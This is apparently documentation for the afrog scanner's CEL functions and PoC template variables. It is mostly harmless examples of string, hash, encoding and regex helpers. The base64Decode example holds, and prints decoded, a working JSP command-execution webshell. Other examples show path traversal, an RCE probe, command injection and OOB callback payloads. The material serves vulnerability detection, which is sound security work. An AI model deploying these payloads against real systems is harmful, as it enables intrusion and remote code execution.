内置函数源码位置：`v2\pkg\runner\celcompile.go`

## 目录

| 名称 | 用法（示例） |
| --- | --- |
| [brute](#brute) | rules.<name>.brute |
| [randomInt](#randomint) | randomInt(min, max) |
| [randomLowercase](#randomlowercase) | randomLowercase(length) |
| [上传默认变量](#upload-default-vars) | `{{rboundary}}` / `{{rfilename}}` / `{{rbody}}` |
| [Delete Helper](#delete-helper) | `jspDelete(rbody)` / `phpDelete(rbody)` |
| [bcontains](#bcontains) | response.body.bcontains(b'...') |
| [ibcontains](#ibcontains) | response.body.ibcontains(b'...') |
| [contains](#contains) | response.headers["k"].contains("...") |
| [icontains](#icontains) | response.headers["k"].icontains("...") |
| [replaceAll](#replaceall) | replaceAll(text, old, new) |
| [length](#length) | length(value) |
| [trim](#trim) | trim(text) |
| [toUpper](#toupper) | toUpper(text) |
| [toLower](#tolower) | toLower(text) |
| [toUtf8](#toutf8) | toUtf8(text) |
| [toBytes](#tobytes) | toBytes(text) |
| [md5](#md5) | md5(text) |
| [base64](#base64) | base64(text) |
| [base64Decode](#base64decode) | base64Decode(text) |
| [urlencode](#urlencode) | urlencode(text) |
| [urldecode](#urldecode) | urldecode(text) |
| [hex](#hex) | hex(text/bytes) |
| [hexdecode](#hexdecode) | hexdecode(hexString) |
| [pkcs7Pad](#pkcs7pad) | pkcs7Pad(text/bytes, 16) |
| [zeroPad](#zeropad) | zeroPad(text/bytes, 16) |
| [日期](#date) | year()/shortyear()/month()/day()/timestamp_second()/timestamp_milli() |
| [versionCompare](#versioncompare) | versionCompare(v1, op, v2) |
| [bsubmatch](#bsubmatch) | "re".bsubmatch(response.body) |
| [bsubmatchall](#bsubmatchall) | "re".bsubmatchall(response.body) |
| [bmatches](#bmatches) | "re".bmatches(response.body) |
| [bcount](#bcount) | "re".bcount(response.body) |
| [rmatches](#rmatches) | "re".rmatches(response_text) |
| [rcount](#rcount) | "re".rcount(response_text) |
| [OOB](#oob) | oobCheck(protocol, timeout) / oobEvidence() |
| [Ysoserial](#ysoserial) | ysoserial(payload, command, encode) |
| [AesCBC](#aescbc) | aesCBC(text, key, iv) |
| [AesECB](#aesecb) | aesECB(text, key) / aesECBNoPad(text, key) |
| [需要人工验证](#manual-verification) | extractors.tips |
| [SQL 盲注](#sql-blind) | response.latency |
| [-validate 参数](#validate-arg) | afrog -validate /path/to/poc.yaml |

<a id="brute"></a>

### brute（规则级枚举）

`brute` 不是 CEL 内置函数，而是 `rules.<name>.brute` 的规则能力：用于枚举一个或多个变量（payload），在同一条规则内自动发起多次请求并复用同一个 `expression`。

示例（枚举路径）：

```yaml
rules:
  r0:
    brute:
      mode: clusterbomb
      commit: winner
      continue: false
      p:
        - /phpinfo.php
        - /info.php
        - /test.php
    request:
      method: GET
      path: "{{p}}"
    expression: response.status == 200 && response.body.bcontains(b"PHP Version")
expression: r0()
```

默认值：
如果你只写 payload 变量，没有显式写 `mode`、`commit`、`continue`，默认等价于：

```yaml
brute:
  mode: clusterbomb
  commit: winner
  continue: false
  p:
    - /
    - /jeecg-boot
```

含义：
- 默认使用 `clusterbomb`
- 默认使用 `winner`
- 默认 `continue: false`
- 如果只有一个变量，实际就是按列表顺序逐个执行，命中后立即停止

与 brute 相关的变量：
- brute payload 变量：例如上例的 `p`，可直接在模板里引用 `{{p}}`
- 截断标记：`__brute_truncated_<rule>`（bool），例如 `__brute_truncated_r0`

`commit` / `continue` 语义：
- `commit: winner`：保留第一组命中的变量、请求和响应
- `commit: first`：当前实现与 `winner` 等价
- `commit: last`：如果有多次命中，保留最后一次命中的结果
- `commit: none`：不保留 brute 变量本身，但保留命中的请求和响应
- `continue: false`：命中即停
- `continue: true`：继续把列表跑完，再按 `commit` 决定最终保留哪次结果

动态列表示例（配合 `output`）：

```yaml
rules:
  r0:
    request:
      method: GET
      path: /api/templates
    expression: response.status == 200
    output:
      id_matches: '"\"id\":\"(?P<tid>[0-9]+)\"".bsubmatchall(response.body)'

  r1:
    brute:
      mode: clusterbomb
      commit: winner
      continue: false
      template_id: id_matches["tid"]
    request:
      method: GET
      path: /api/check?id={{template_id}}
    expression: response.status == 200 && response_text.icontains("success")
expression: r0() && r1()
```

### randomInt

生成一个指定长度的随机数字

生成一个 10000, 99999 之间的随机数

```
r1: randomInt(10000, 99999)
```

生成一个 800000000, 1000000000 之间的随机数

```
r1: randomInt(800000000, 1000000000)
```

randomInt 完整示例

```yaml
id: random-int-demo

info:
  name: Random Integer Demo
  author: zan8in
  severity: info

set:
  r1: randomInt(10000, 99999)
  r2: randomInt(800000000, 1000000000)
rules:
  r0:
    request:
      method: GET
      path: /r1={{r1}}&r2={{r2}}
    expression: true
expression: r0()
```

请求包

```
GET /r1=60501&r2=986034118 HTTP/1.1
Host: 192.168.66.166
```

### randomLowercase

生成一个指定长度的随机字符串

生成一个长度 6 的字符串

```
randstr: randomLowercase(6)
```

randomLowercase 完整示例

```yaml
id: random-string-demo

info:
  name: Random String Demo
  author: zan8in
  severity: info

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
rules:
  r0:
    request:
      method: POST
      path: /filename={{randstr}}.php
      body: "{{randbody}}"
    expression: true
expression: r0()
```

请求包

```
POST /filename=xszgrr.php HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_9_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1944.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded

uxqbyjmetnfxsvxdqeirapxmrzwolksf
```

<a id="upload-default-vars"></a>

### 上传默认变量

这一组不是 CEL 函数，而是 Afrog 为文件上传 PoC 提供的内置默认变量。  
它们可以直接在 `rules.request.path`、`headers`、`body`、`raw` 的 `{{...}}` 模板中使用，无需先在 `set` 中声明。

目前支持：
- `{{rboundary}}`：默认 8 位随机小写字母，适合 multipart `boundary`
- `{{rfilename}}`：默认 6 位随机小写字母，适合作为上传文件名基础部分
- `{{rbody}}`：默认 10 位随机小写字母，适合作为验证标记串

最常见的使用场景是文件上传 PoC：

```yaml
rules:
  r0:
    request:
      method: POST
      path: /upload
      headers:
        Content-Type: multipart/form-data; boundary=----{{rboundary}}
      body: |
        ------{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{rfilename}}.jsp"
        Content-Type: image/jpeg

        hello-{{rbody}}
        ------{{rboundary}}--
    expression: response.status == 200
```

兼容规则：
- 如果你自己在 `set` 中显式声明了同名变量，仍然以 `set` 为准
- 如果你没有声明，引擎会自动注入默认值
- 同一个 `target × poc` 执行周期内，这些值保持一致，方便上传和验证两步共用

如果你只想快速查这类能力，也可以看：[内置便捷变量与 Helper 速查](内置便捷变量与 Helper 速查)

<a id="delete-helper"></a>

### Delete Helper

这一组是内置 Helper 函数，用来快速生成“输出标记并自删除”的验证文件内容。  
最适合文件上传漏洞验证场景。

目前支持：
- `jspDelete(rbody)`：输出 `rbody`，然后删除当前 JSP 文件
- `phpDelete(rbody)`：输出 `rbody`，然后删除当前 PHP 文件
- `aspxDelete(rbody)`：输出 `rbody`，然后删除当前 ASPX 文件
- `aspDelete(rbody)`：输出 `rbody`，然后删除当前 ASP 文件

JSP 示例：

```yaml
rules:
  r0:
    request:
      method: POST
      path: /upload
      headers:
        Content-Type: multipart/form-data; boundary=----{{rboundary}}
      body: |
        ------{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{rfilename}}.jsp"
        Content-Type: image/jpeg

        {{jspDelete(rbody)}}
        ------{{rboundary}}--
    expression: response.status == 200
```

PHP 示例：

```yaml
set:
  marker: randomLowercase(10)
rules:
  r0:
    request:
      method: POST
      path: /upload.php
      body: "{{phpDelete(marker)}}"
    expression: response.status == 200
```

设计原则：
- `rbody` 或 `marker` 只负责“随机标记”
- `xxxDelete(...)` 只负责“生成对应语言的自删除验证文件内容”
- 仍然保留完全原生的 `body` 写法，不强制你使用这些 Helper

相关速查页：
- [内置便捷变量与 Helper 速查](内置便捷变量与 Helper 速查)

### bcontains

验证一个[]byte 是否包含另一个[]byte 的函数,区分大小写

```
response.body.bcontains(b'ThinkPHP')
response.raw_header.bcontains(b'Set-Cookie')
```

### ibcontains

验证一个[]byte 是否包含另一个[]byte 的函数,不区分大小写

```
response.body.ibcontains(b'thinkphp')
response.raw_header.ibcontains(b'set-cookie')
```

### contains

验证一个字符串是否包含另一个字符串的函数,区分大小写

```
response.headers["content-type"].icontains("application/json")
```

### icontains

验证一个字符串是否包含另一个字符串的函数,不区分大小写

```
response.headers["location"].icontains("zabbix.php?action=dashboard.view")
```

### replaceAll

用于替换字符串中的所有匹配项

基本用法

```
r1: replaceAll("this is a test", "test", "Test")
```

完整示例

```yaml
id: replace-all-demo

info:
  name: ReplaceAll Demo
  author: zan8in
  severity: info

set:
  r1: replaceAll("this is a test", "test", "Test")
rules:
  r0:
    request:
      method: POST
      path: /
      body: "{{r1}}"
    expression: true
expression: r0()
```

请求包

```
POST / HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2226.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded

this is a Test
```

### length

返回字符串或字节数组的长度。
`length` 函数被重载以支持两种主要的数据类型：`字符串 (string)` 和 `字节数组 (bytes)`，返回 int 类型。

```yaml
length(response.body) >= 1165
```

### trim

去除字符串首尾空白字符（等价于 Go 的 `strings.TrimSpace`）。

- 仅去除两端：空格、制表符、回车换行等空白符
- 不会删除字符串中间的空白

基本用法：

```text
trim("  admin  ") == "admin"
trim("   致远 OA ") == "致远 OA"
```

PoC 中常见用法（清理提取结果/头字段的前后空白）：

```yaml
rules:
  r0:
    request:
      method: GET
      path: /
    expression: |
      trim(response.headers["content-type"]).icontains("text/html")
expression: r0()
```

### toUpper

字符串转为大写

```
r1: toUpper("admin")
```

结果

```
ADMIN
```

### toLower

字符串转为小写

```
r1: toLower("Admin")
```

结果

```
admin
```

### toUtf8

将字符串或字节流转换为 UTF-8 字符串

```
toUtf8(response.body).icontains("致远")
toUtf8("中文")
```

### toBytes

将字符串转换为字节数组（bytes）。

基本用法

```
toBytes("abc")
```

常见用法（按字节截取）

```
substr(toBytes("0123456789abcdefXYZ"), 0, 16)
```

### md5

md5 加密

加密一个随机 Int 类型变量

```
md5str: md5(string(randomInt(10000000, 50000000)))
```

加密一个随机 string 类型变量

```
md5str: md5(randomLowercase(16))
```

加密一个字符串

```
md5str: md5("123456")
```

md5 完整示例

创建 md5-demo.yaml 文件，编写内容

```yaml
id: md5-demo

info:
  name: MD5 Demo
  author: zan8in
  severity: info

set:
  md5str-1: md5(string(randomInt(10000000, 50000000)))
  md5str-2: md5(randomLowercase(16))
  r3: md5("123456")
rules:
  r0:
    request:
      method: GET
      path: /
      headers:
        md5-1: "{{md5str-1}}"
        md5-2: "{{md5str-2}}"
        md5-3: "{{r3}}"
    expression: true
expression: r0()
```

请求包

```text
GET / HTTP/1.1
Host: 192.168.66.166
Md5-1: a1291a39f613c3351516bf1e30ef3f40
Md5-2: 30272788dca037d61cb8e6790c61692f
Md5-3: e10adc3949ba59abbe56e057f20f883e
```

### base64

对字符串或字节数组进行 Base64 编码

编码一个字符串

```
admin: base64("admin:admin")
```

编码一个字节数组

```
user: base64(bytes("user:user"))
```

编码一个变量

```
rInt1: randomInt(800000000, 1000000000)
rInt2: randomInt(800000000, 1000000000)
result: base64(string(rInt1+rInt2))
```

base64 完整示例

```yaml
id: base64-demo

info:
  name: Base64 Demo
  author: zan8in
  severity: info

set:
  admin: base64("admin:admin")
  user: base64(bytes("user:user"))
  rInt1: randomInt(800000000, 1000000000)
  rInt2: randomInt(800000000, 1000000000)
  result: base64(string(rInt1+rInt2))
rules:
  r0:
    request:
      method: POST
      path: /
      headers:
        Authorization: "Basic {{admin}}"
        User: "{{user}}"
      body: "{{result}}"
    expression: true
expression: r0()
```

请求包

```
POST / HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_8_4) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/49.0.2656.18 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Authorization: Basic YWRtaW46YWRtaW4=
User: dXNlcjp1c2Vy

MTc0ODQzNDI5Nw==
```

### base64Decode

对字符串或字节数组进行 Base64 解码

base64 完整示例

```yaml
id: base64-decode-demo

info:
  name: Base64 Decode Demo
  author: zan8in
  severity: info

set:
  bodystr: base64Decode("REJTVEVQIFYzLjAgICAgIDM1NSAgICAgICAgICAgICAwICAgICAgICAgICAgICAgNjY2ICAgICAgICAgICAgIERCU1RFUD1PS01MbEtsVg0KT1BUSU9OPVMzV1lPU1dMQlNHcg0KY3VycmVudFVzZXJJZD16VUNUd2lnc3ppQ0FQTGVzdzRnc3c0b0V3VjY2DQpDUkVBVEVEQVRFPXdVZ2hQQjNzekIzWHdnNjYNClJFQ09SRElEPXFMU0d3NFNYekxlR3c0VjN3VXczelVvWHdpZDYNCm9yaWdpbmFsRmlsZUlkPXdWNjYNCm9yaWdpbmFsQ3JlYXRlRGF0ZT13VWdoUEIzc3pCM1h3ZzY2DQpGSUxFTkFNRT1xZlRkcWZUZHFmVGRWYXhKZUFKUUJSbDNkRXhReVlPZE5BbGZlYXhzZEdoaXlZbFRjQVRkTjFsaU40S1h3aVZHemZUMmRFZzYNCm5lZWRSZWFkRmlsZT15UldaZEFTNg0Kb3JpZ2luYWxDcmVhdGVEYXRlPXdMU0dQNG9FekxLQXo0PWl6PTY2DQo8JUAgcGFnZSBsYW5ndWFnZT0iamF2YSIgaW1wb3J0PSJqYXZhLnV0aWwuKixqYXZhLmlvLioiIHBhZ2VFbmNvZGluZz0iVVRGLTgiJT48JSFwdWJsaWMgc3RhdGljIFN0cmluZyBleGN1dGVDbWQoU3RyaW5nIGMpIHtTdHJpbmdCdWlsZGVyIGxpbmUgPSBuZXcgU3RyaW5nQnVpbGRlcigpO3RyeSB7UHJvY2VzcyBwcm8gPSBSdW50aW1lLmdldFJ1bnRpbWUoKS5leGVjKGMpO0J1ZmZlcmVkUmVhZGVyIGJ1ZiA9IG5ldyBCdWZmZXJlZFJlYWRlcihuZXcgSW5wdXRTdHJlYW1SZWFkZXIocHJvLmdldElucHV0U3RyZWFtKCkpKTtTdHJpbmcgdGVtcCA9IG51bGw7d2hpbGUgKCh0ZW1wID0gYnVmLnJlYWRMaW5lKCkpICE9IG51bGwpIHtsaW5lLmFwcGVuZCh0ZW1wKyJcbiIpO31idWYuY2xvc2UoKTt9IGNhdGNoIChFeGNlcHRpb24gZSkge2xpbmUuYXBwZW5kKGUuZ2V0TWVzc2FnZSgpKTt9cmV0dXJuIGxpbmUudG9TdHJpbmcoKTt9ICU+PCVpZigiYXNhc2QzMzQ0NSIuZXF1YWxzKHJlcXVlc3QuZ2V0UGFyYW1ldGVyKCJwd2QiKSkmJiEiIi5lcXVhbHMocmVxdWVzdC5nZXRQYXJhbWV0ZXIoImNtZCIpKSl7b3V0LnByaW50bG4oIjxwcmU+IitleGN1dGVDbWQocmVxdWVzdC5nZXRQYXJhbWV0ZXIoImNtZCIpKSArICI8L3ByZT4iKTt9ZWxzZXtvdXQucHJpbnRsbigiOi0pIik7fSU+NmU0ZjA0NWQ0Yjg1MDZiZjQ5MmFkYTdlMzM5MGQ3Y2U=")
rules:
  r0:
    request:
      method: POST
      path: /
      body: "{{bodystr}}"
    expression: true
expression: r0()
```

请求包

```
POST / HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/37.0.2049.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded

DBSTEP V3.0     355             0               666             DBSTEP=OKMLlKlV
OPTION=S3WYOSWLBSGr
currentUserId=zUCTwigsziCAPLesw4gsw4oEwV66
CREATEDATE=wUghPB3szB3Xwg66
RECORDID=qLSGw4SXzLeGw4V3wUw3zUoXwid6
originalFileId=wV66
originalCreateDate=wUghPB3szB3Xwg66
FILENAME=qfTdqfTdqfTdVaxJeAJQBRl3dExQyYOdNAlfeaxsdGhiyYlTcATdN1liN4KXwiVGzfT2dEg6
needReadFile=yRWZdAS6
originalCreateDate=wLSGP4oEzLKAz4=iz=66
<%@ page language="java" import="java.util.*,java.io.*" pageEncoding="UTF-8"%><%!public static String excuteCmd(String c) {StringBuilder line = new StringBuilder();try {Process pro = Runtime.getRuntime().exec(c);BufferedReader buf = new BufferedReader(new InputStreamReader(pro.getInputStream()));String temp = null;while ((temp = buf.readLine()) != null) {line.append(temp+"\n");}buf.close();} catch (Exception e) {line.append(e.getMessage());}return line.toString();} %><%if("asasd33445".equals(request.getParameter("pwd"))&&!"".equals(request.getParameter("cmd"))){out.println("<pre>"+excuteCmd(request.getParameter("cmd")) + "</pre>");}else{out.println(":-)");}%>6e4f045d4b8506bf492ada7e3390d7ce
```

### urlencode

对字符串或字节数组进行 Url 编码

```
password: urlencode(base64("1234"))

```

urlencode 完整示例

```yaml
id: url-encode-demo

info:
  name: Url Encode Demo
  author: zan8in
  severity: info

set:
  filename: randomLowercase(4) + ".txt"
  content: randomLowercase(8)
  base64Url: urlencode(base64("`echo " + content + " > " + filename + "`"))
  password: urlencode(base64("1234"))
  bodystr: |
    <%@Register
        TagPrefix = 'x'
        Namespace = 'System.Runtime.Remoting.Services'
        Assembly = 'System.Runtime.Remoting, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089'
    %>
    <x:RemotingService runat='server'
        Context-Response-ContentType='xxx'
    />
  payload: urlencode(bodystr)
rules:
  r0:
    request:
      method: POST
      path: /user=admin&psw={{password}}&base64Url={{base64Url}}
      body: "{{payload}}"
    expression: true
expression: r0()
```

请求包

```
POST /user=admin&psw=MTIzNA%3D%3D&base64Url=YGVjaG8gZWFwZGh4aWogPiBlcGdkLnR4dGA%3D HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.2309.372 Safari/537.36
Content-Type: application/x-www-form-urlencoded

%3C%25%40Register%0A++++TagPrefix+%3D+%27x%27%0A++++Namespace+%3D+%27System.Runtime.Remoting.Services%27%0A++++Assembly+%3D+%27System.Runtime.Remoting%2C+Version%3D4.0.0.0%2C+Culture%3Dneutral%2C+PublicKeyToken%3Db77a5c561934e089%27%0A%25%3E%0A%3Cx%3ARemotingService+runat%3D%27server%27%0A++++Context-Response-ContentType%3D%27xxx%27%0A%2F%3E%0A
```

### urldecode

对字符串或字节数组进行 Url 解码

```
url: urldecode("https%3A%2F%2Fexample%2Ecom")
```

urldecode 完整示例

```yaml
id: url-decode-demo

info:
  name: Url Decode Demo
  author: zan8in
  severity: info

set:
  url: urldecode("https%3A%2F%2Fexample%2Ecom")
rules:
  r0:
    request:
      method: GET
      path: /
      headers:
        Referer: "{{url}}"
    expression: true
expression: r0()
```

请求包

```
GET / HTTP/1.1
Host: 192.168.66.166
Referer: https://example.com
```

### hex

将字节数组（bytes）或字符串编码为 hex 字符串（小写）。

基本用法

```
hex(b"ABC")
hex("ABC")
```

### hexdecode

对字符串进行 hex 解码

hexdecode 完整示例

```yaml
id: hex-decode-demo

info:
  name: Hex Decode Demo
  author: zan8in
  severity: info

set:
  hexbody: hexdecode("789c0bf06666e16200819c8abcf02241510f4e201b84851864189cc35c758d0c8c8c754dcc8d4cccf44a2a4a42433819981fdb05a79e63f34b2dade0666064f9cac8c0c0023201a83a3ec43538842bc09b91498e1997b1126071a026862d8d506d1896b0422c41b320c09b950da2979121024887824d02000d3f1fcb")
rules:
  r0:
    request:
      method: POST
      path: /
      body: "{{hexbody}}"
    expression: true
expression: r0()
```

请求包

```
POST / HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded

x�
�ff�b�����"AQN �d��\u�
?�!H��MJBC8����c�K-��f`d�����2�:>�58�+���I���`q�&�-�Pm��B,A� ���
```

### pkcs7Pad

对字符串或字节数组进行 PKCS7 padding，返回 bytes（常用于 AES 这类 16 字节分组算法）。

基本用法（补齐到 16 的倍数）

```
pkcs7Pad("abc", 16)
```

### zeroPad

对字符串或字节数组进行 Zero padding（补 0x00），返回 bytes。

基本用法（补齐到 16 的倍数）

```
zeroPad("abc", 16)
```

<a id="date"></a>

### 日期

各种日期格式拼接

年
比如：2023

```
year = year()
```

年简写
比如：23

```
shortYear = shortyear()
```

月份
比如：12

```
month = month()
```

日
比如：02

```
day = day()
```

当前时间戳（秒）

```
tsecond = timestamp_second()
```

当前时间戳（毫秒）

```
tmilli = timestamp_milli()
```

拼接示例

```
data = "1;1;" + timestamp_milli()
```

完整示例

```yaml
id: date-demo

info:
  name: Date Demo
  author: zan8in
  severity: info

set:
  year: year()
  shortYear: shortyear()
  month: month()
  day: day()
  tsecond: timestamp_second()
  millisecond: tsecond + "000"
  pathname: shortyear() + month()
  logfile: shortyear() + "_" + month() + "_" + day() + ".log"
rules:
  r0:
    request:
      method: GET
      path: /log={{pathname}}/{{logfile}}
      headers:
        Y: "{{year}}"
        S: "{{shortYear}}"
        M: "{{month}}"
        D: "{{day}}"
        T: "{{tsecond}}"
        MS: "{{millisecond}}"
        L: "log={{pathname}}/{{logfile}}"
    expression: true
expression: r0()
```

请求包

```
GET /log=2312/23_12_11.log HTTP/1.1
Host: 192.168.66.166
S: 23
M: 12
D: 11
T: 1702266237
Ms: 1702266237000
L: log=2312/23_12_11.log
Y: 2023
```

### versionCompare

用于类似 2.89.1 > 2.67.30 版本号大小的判断，返回 True / False

versionCompare 完整示例

```yaml
id: CVE-2023-46604

info:
  name: Apache ActiveMQ RCE
  author: zan8in
  severity: critical

set:
  hostname: request.url.host
  host: request.url.domain
  port: request.url.port
rules:
  r0:
    request:
      type: tcp
      host: "{{host}}:61616"
      data: "\n"
      read-size: 1024
    expression: response.raw.ibcontains(b'ActiveMQ')
    extractors:
      - type: regex
        extractor:
          ext1: '"ProviderVersion.+(?P<version>[0-9]\\.[0-9]{1,2}\\.[0-9]{1,2})".bsubmatch(response.raw)'
          version: ext1["version"]
  r1:
    request:
      type: tcp
      host: "{{host}}:61616"
      data: "\n"
      read-size: 1024
    expression: |
      versionCompare(string(version),"<","5.15.16") ||
      (versionCompare(string(version),">","5.16.0") && versionCompare(string(version),"<","5.16.7")) ||
      (versionCompare(string(version),">","5.17.0") && versionCompare(string(version),"<","5.17.6")) ||
      (versionCompare(string(version),">","5.18.0") && versionCompare(string(version),"<","5.18.3"))
expression: r0() && r1()
```

### bsubmatch

正则表达式处理中的一个函数，用于获取与指定子表达式匹配的部分字符串，用于提取匹配的子表达式内容。

返回值：提取匹配的子表达式内容

#### 新手必看：从 response.body 提取文本（尤其是中文）推荐写法

`response.body` 是字节流（bytes），如果响应是 GBK/GB2312 等编码，直接对 `response.body` 做正则提取很容易出现中文乱码/提取失败。

推荐做法是：先用 `response_text`（已自动转成 UTF-8 的字符串），再用 `submatch` 提取。

常见迁移（写新 PoC 也建议用这一套）：

- `"<title>(?P<t>.+)</title>".bsubmatch(response.body)` → `"<title>(?P<t>.+)</title>".submatch(response_text)`

示例（提取网页标题）：

```yaml
rules:
  r0:
    request:
      method: GET
      path: /
    expression: response.status == 200
    output:
      title_m: '"<title>(?P<t>.+)</title>".submatch(response_text)'
      title: title_m["t"]
```

bsubmatch 完整示例

r0: 当登录请求成功且响应头包含 Set-Cookie 时，将其提取为变量 cookie。

r1: 使用提取的 Cookie 访问首页 /index.php。

```yaml
id: bsubmatch-demo

info:
  name: Regex bsubmatch Demo
  author: zan8in
  severity: info

rules:
  r0:
    request:
      method: POST
      path: /login.php
      body: "username=admin&password=123456"
    expression: true
    output:
      search: '"Set-Cookie: (?P<cookie>.+)".bsubmatch(response.raw_header)'
      cookie: search["cookie"]
  r1:
    request:
      method: GET
      path: /index.php
      headers:
        Cookie: "{{cookie}}"
    expression: true
expression: r0()
```

r0 请求

```
POST /login.php HTTP/1.1
Host: 192.168.66.166
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1985.67 Safari/537.36
Content-Type: application/x-www-form-urlencoded

username=admin&password=123456
```

r0 响应

```
HTTP/1.1 302
Content-Type: text/html; charset=iso-8859-1
Date: Mon, 11 Dec 2023 06:06:42 GMT
Server: Apache/2.4.39 (Win64) OpenSSL/1.1.1b mod_fcgid/2.3.9a mod_log_rotate/1.02
Set-Cookie: PHPSESSID=xxx.xxx; Path="/"
```

r1 请求

```
GET /index.php HTTP/1.1
Host: 192.168.66.166
Cookie: PHPSESSID=xxx.xxx; Path="/"
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/36.0.1985.67 Safari/537.36
```

r1 响应

```
HTTP/1.1 200
Server: Apache/2.4.39 (Win64) OpenSSL/1.1.1b mod_fcgid/2.3.9a mod_log_rotate/1.02
Content-Length: 326
Content-Type: text/html; charset=iso-8859-1
Date: Mon, 11 Dec 2023 06:06:42 GMT

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>Admin Panel</title>
</head><body>
<h1>Console</h1>
...
</body></html>
```

### bsubmatchall

正则表达式处理中的一个函数，用于提取所有匹配到的命名分组内容。

返回值：`map[string][]string`

常见使用场景：

- 响应里存在多个相同字段（如多个 `id`、`token`、`name`），需要全部提取出来
- 配合 `brute` 遍历动态提取到的列表，对每个候选值继续验证

示例：

```yaml
id: bsubmatchall-demo

info:
  name: Regex bsubmatchall Demo
  author: zan8in
  severity: info

rules:
  r0:
    request:
      method: GET
      path: /api/templates
    expression: response.status == 200
    output:
      id_matches: '"\"id\":\"(?P<tid>[0-9]+)\"".bsubmatchall(response.body)'

  r1:
    brute:
      mode: clusterbomb
      commit: winner
      continue: false
      template_id: id_matches["tid"]
    request:
      method: GET
      path: /api/check?id={{template_id}}
    expression: response.status == 200 && response_text.icontains("success")
expression: r0() && r1()
```

说明：

- `id_matches` 的类型是 `map[string][]string`
- `id_matches["tid"]` 返回一个列表，例如 `["11", "22", "33"]`
- 如果只需要第一个匹配值，还是用 `bsubmatch`
- 如果响应体是中文或带 `charset=`，更推荐用 `submatchall(response_text)`

### bmatches

用于检查一个字符串是否与正则表达式匹配。

返回值：True / False

#### 新手必看：正则匹配 response.body（尤其是中文）推荐写法

`response.body` 是字节流（bytes）。如果你用 `"中文".bmatches(response.body)` 这类写法，遇到非 UTF-8 编码时很容易匹配不到。

推荐写法是用 `response_text`（UTF-8 字符串）配合 `rmatches`：

- `"中文".bmatches(response.body)` → `"中文".rmatches(response_text)`

示例（判断页面是否包含“致远”）：

```yaml
rules:
  r0:
    request:
      method: GET
      path: /
    expression: response.status == 200 && ".*致远.*".rmatches(response_text)
expression: r0()
```

读取文件 /etc/passwd 并验证是否成功读取

```yaml
id: fileread-demo

info:
  name: File Read Demo
  author: zan8in
  severity: info

rules:
  r0:
    request:
      method: POST
      path: /download.php?file=../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

执行系统命令`id`并验证是否成功执行

```yaml
id: rce-demo

info:
  name: Remote Code Execution Demo
  author: zan8in
  severity: info

rules:
  r0:
    request:
      method: POST
      path: /rce.php?cmd=id
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

### bcount

用于统计：某个正则在 `bytes`（例如 `response.body`）里命中了多少次。

返回值：int

基本用法：

```text
"pattern".bcount(response.body)
```

示例（统计 response.body 里出现多少个 `<title>...</title>`）：

```yaml
rules:
  r0:
    request:
      method: GET
      path: /
    expression: |
      response.status == 200 &&
      "(?is)<title[^>]*>.*?</title>".bcount(response.body) > 1
expression: r0()
```

### rmatches

用于在字符串上进行正则匹配（返回 True / False）。

它的定位是：当你需要对响应文本做正则判断时，直接使用 `response_text` 配合 `rmatches`。

```text
"pattern".rmatches(response_text)
```

### rcount

用于统计：某个正则在 `string`（例如 `response_text`）里命中了多少次。

返回值：int

基本用法：

```text
"pattern".rcount(response_text)
```

示例（先用 `response_text` 适配非 UTF-8 页面，再统计标题出现次数）：

```yaml
rules:
  r0:
    request:
      method: GET
      path: /
    expression: |
      response.status == 200 &&
      "(?is)<title[^>]*>.*?</title>".rcount(response_text) >= 1
expression: r0()
```

<a id="oob"></a>

### OOB

OOB（带外）用于验证“无回显”的漏洞利用：先让目标主动访问一段外部地址，再通过 OOB 平台查询是否收到访问记录。

OOB 漏洞验证要求先配置 OOB 环境，[配置教程](https://github.com/zan8in/afrog?tab=readme-ov-file#ceye-configuration)

PoC 中默认提供 `oob` 变量，无需再在 `set:` 中初始化。

- `{{oob.HTTP}}`：OOB 的 HTTP URL，一般用于 `curl {{oob.HTTP}}`
- `{{oob.DNS}}`：OOB 的 DNS 域名，一般用于 `ping {{oob.DNS}}`
- `oobCheck(protocol, timeout)`：等待 OOB 命中（`protocol` 可用 `oob.ProtocolHTTP/oob.ProtocolDNS` 或 `"http"/"dns"`；推荐：dns=5、http=3）
- `oobEvidence()`：获取 OOB 命中证据摘要（命中后返回 `protocol/count/last_at` + 最近几条命中记录摘要）

推荐实践：
- 一般将“触发成功”的条件与 `oobCheck` 组合在同一个 `expression`：例如 `response.status == 200 && oobCheck("http", 3)`
- 超时建议：HTTP 通常用 `3`；DNS 通常用 `5`；若回连可能异步触发（队列/定时任务/出网慢），可逐步提高到 `8~15`
